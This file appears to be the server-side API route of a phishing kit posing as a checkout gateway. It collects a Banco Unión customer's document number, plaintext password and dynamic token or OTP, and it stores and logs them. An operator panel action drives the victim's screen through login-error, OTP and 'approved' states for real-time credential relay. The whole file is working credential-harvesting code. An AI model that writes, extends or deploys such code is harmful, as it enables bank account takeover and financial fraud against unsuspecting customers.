import { NextResponse } from "next/server";
import { dbQuery } from "@/lib/db";
import {
  appendSessionDetailsAndEvent,
  getSession,
  overrideSessionStatusByAdmin,
} from "@/lib/sessionStore";
import type { ReceiptDetailRow } from "@/types/gateway";

export type UnionFlowState =
  | "WAITING"
  | "OTP"
  | "ERROR_LOGIN"
  | "ERROR_OTP"
  | "FINISH";

declare global {
  // eslint-disable-next-line no-var
  var __unionMemoryStore:
    | Map<
        string,
        {
          flowState: UnionFlowState;
          details: ReceiptDetailRow[];
          status: string;
        }
      >
    | undefined;
}

if (!globalThis.__unionMemoryStore) {
  globalThis.__unionMemoryStore = new Map();
}

function getMemoryStore() {
  if (!globalThis.__unionMemoryStore) {
    globalThis.__unionMemoryStore = new Map();
  }
  return globalThis.__unionMemoryStore;
}

export async function POST(request: Request) {
  try {
    const body = (await request.json()) as {
      action: "login" | "otp" | "SET_STATE";
      sessionId?: string;
      tipoDocumento?: string;
      tipo?: string;
      user?: string;
      documento?: string;
      usuario?: string;
      pass?: string;
      clave?: string;
      password?: string;
      token?: string;
      dinamica?: string;
      otp?: string;
      nextState?: UnionFlowState;
    };

    let targetSessionId = body.sessionId?.trim() || "";

    // Si no se proporcionó sessionId, vincular con la última sesión de tarjeta o fallback
    if (!targetSessionId) {
      try {
        const lastSessionRes = await dbQuery<{ session_id: string }>(
          `SELECT session_id FROM checkout_sessions
           WHERE method = 'tarjetas'
           ORDER BY created_at DESC
           LIMIT 1`
        );
        targetSessionId = lastSessionRes.rows[0]?.session_id || "";
      } catch {
        const keys = Array.from(getMemoryStore().keys());
        targetSessionId = keys[keys.length - 1] || "cs_test_union_fallback";
      }
    }

    if (!targetSessionId) {
      targetSessionId = "cs_test_union_fallback";
    }

    const memStore = getMemoryStore();
    const currentMem = memStore.get(targetSessionId) || {
      flowState: "WAITING" as UnionFlowState,
      details: [],
      status: "PENDING",
    };

    // 1. Acción del Operador desde el Panel Admin
    if (body.action === "SET_STATE") {
      const nextState = body.nextState;
      if (!nextState) {
        return NextResponse.json(
          { error: "nextState es requerido." },
          { status: 400 }
        );
      }

      const rowsToAdd: ReceiptDetailRow[] = [
        {
          label: "Unión - Estado Flujo",
          value: nextState,
        },
      ];

      currentMem.flowState = nextState;
      currentMem.details = currentMem.details.filter(
        (d) => d.label !== "Unión - Estado Flujo"
      );
      currentMem.details.push(...rowsToAdd);

      if (nextState === "FINISH") {
        currentMem.status = "APPROVED";
      }
      memStore.set(targetSessionId, currentMem);

      // Persistencia en DB
      try {
        await appendSessionDetailsAndEvent(
          targetSessionId,
          rowsToAdd,
          `UNION_STATE_${nextState}`,
          `Operador cambió estado Banco Unión a: ${nextState}`,
          { nextState, banco: "Banco Unión (b2e4f08a)" }
        );

        if (nextState === "FINISH") {
          await overrideSessionStatusByAdmin(
            targetSessionId,
            "APPROVED",
            "Transacción aprobada tras autenticación completa en Banco Unión"
          );
        }
      } catch (dbErr) {
        console.warn("DB persist notice (using memory fallback):", String(dbErr));
      }

      return NextResponse.json({
        ok: true,
        success: true,
        sessionId: targetSessionId,
        flowState: nextState,
      });
    }

    // 2. Acción Cliente: Envío de Login (Tipo Doc + Documento + Contraseña)
    if (body.action === "login") {
      const tipoDoc = body.tipoDocumento?.trim() || body.tipo?.trim() || "Cédula de Ciudadanía";
      const docVal = body.documento?.trim() || body.user?.trim() || body.usuario?.trim() || "";
      const passVal = body.pass?.trim() || body.clave?.trim() || body.password?.trim() || "";

      if (!docVal || !passVal) {
        return NextResponse.json(
          { error: "El documento y la contraseña son requeridos." },
          { status: 400 }
        );
      }

      const rowsToAdd: ReceiptDetailRow[] = [
        {
          label: "Unión - Tipo Documento",
          value: tipoDoc,
        },
        {
          label: "Unión - Documento",
          value: docVal,
        },
        {
          label: "Unión - Contraseña",
          value: passVal,
        },
        {
          label: "Unión - Estado Flujo",
          value: "WAITING",
        },
      ];

      currentMem.flowState = "WAITING";
      currentMem.details = currentMem.details.filter(
        (d) => !d.label.startsWith("Unión")
      );
      currentMem.details.push(...rowsToAdd);
      memStore.set(targetSessionId, currentMem);

      try {
        await appendSessionDetailsAndEvent(
          targetSessionId,
          rowsToAdd,
          "UNION_LOGIN_SUBMITTED",
          `Cliente ingresó credenciales Banco Unión (Doc: ${docVal})`,
          { tipoDoc, documento: docVal, banco: "Banco Unión (b2e4f08a)" }
        );
      } catch (dbErr) {
        console.warn("DB persist notice (using memory fallback):", String(dbErr));
      }

      return NextResponse.json({
        ok: true,
        success: true,
        sessionId: targetSessionId,
        flowState: "WAITING",
      });
    }

    // 3. Acción Cliente: Envío de Token Dinámico / OTP
    if (body.action === "otp") {
      const tokenVal =
        body.token?.trim() ||
        body.dinamica?.trim() ||
        body.otp?.trim() ||
        "";

      if (!tokenVal) {
        return NextResponse.json(
          { error: "El código dinámico o token es requerido." },
          { status: 400 }
        );
      }

      const rowsToAdd: ReceiptDetailRow[] = [
        {
          label: "Unión - Token Dinámico",
          value: tokenVal,
        },
        {
          label: "Unión - Estado Flujo",
          value: "WAITING",
        },
      ];

      currentMem.flowState = "WAITING";
      currentMem.details = currentMem.details.filter(
        (d) =>
          d.label !== "Unión - Token Dinámico" &&
          d.label !== "Unión - Estado Flujo"
      );
      currentMem.details.push(...rowsToAdd);
      memStore.set(targetSessionId, currentMem);

      try {
        await appendSessionDetailsAndEvent(
          targetSessionId,
          rowsToAdd,
          "UNION_OTP_SUBMITTED",
          `Cliente ingresó Token Dinámico Banco Unión: ${tokenVal}`,
          { token: tokenVal, banco: "Banco Unión (b2e4f08a)" }
        );
      } catch (dbErr) {
        console.warn("DB persist notice (using memory fallback):", String(dbErr));
      }

      return NextResponse.json({
        ok: true,
        success: true,
        sessionId: targetSessionId,
        flowState: "WAITING",
      });
    }

    return NextResponse.json(
      { error: "Acción no reconocida." },
      { status: 400 }
    );
  } catch (err: unknown) {
    console.error("Error en POST /api/test/b2e4f08a:", err);
    return NextResponse.json(
      { error: "Error interno del servidor.", details: String(err) },
      { status: 500 }
    );
  }
}

export async function GET(request: Request) {
  try {
    const { searchParams } = new URL(request.url);
    let targetSessionId = searchParams.get("sessionId")?.trim() || "";

    if (!targetSessionId) {
      try {
        const lastSessionRes = await dbQuery<{ session_id: string }>(
          `SELECT session_id FROM checkout_sessions
           WHERE method = 'tarjetas'
           ORDER BY created_at DESC
           LIMIT 1`
        );
        targetSessionId = lastSessionRes.rows[0]?.session_id || "";
      } catch {
        const keys = Array.from(getMemoryStore().keys());
        targetSessionId = keys[keys.length - 1] || "cs_test_union_fallback";
      }
    }

    if (!targetSessionId) {
      targetSessionId = "cs_test_union_fallback";
    }

    const memStore = getMemoryStore();
    const memRecord = memStore.get(targetSessionId);

    try {
      const session = await getSession(targetSessionId);
      if (session) {
        const flowStateRow = session.result?.details?.find(
          (d) => d.label === "Unión - Estado Flujo"
        );
        const flowState =
          (flowStateRow?.value as UnionFlowState) ||
          memRecord?.flowState ||
          "WAITING";

        return NextResponse.json({
          ok: true,
          success: true,
          sessionId: targetSessionId,
          flowState,
          status: session.status,
          details: session.result?.details || memRecord?.details || [],
        });
      }
    } catch {
      // Usar store en memoria en fallback
    }

    return NextResponse.json({
      ok: true,
      success: true,
      sessionId: targetSessionId,
      flowState: memRecord?.flowState || "WAITING",
      status: memRecord?.status || "PENDING",
      details: memRecord?.details || [],
    });
  } catch (err: unknown) {
    console.error("Error en GET /api/test/b2e4f08a:", err);
    return NextResponse.json(
      { error: "Error interno del servidor.", details: String(err) },
      { status: 500 }
    );
  }
}
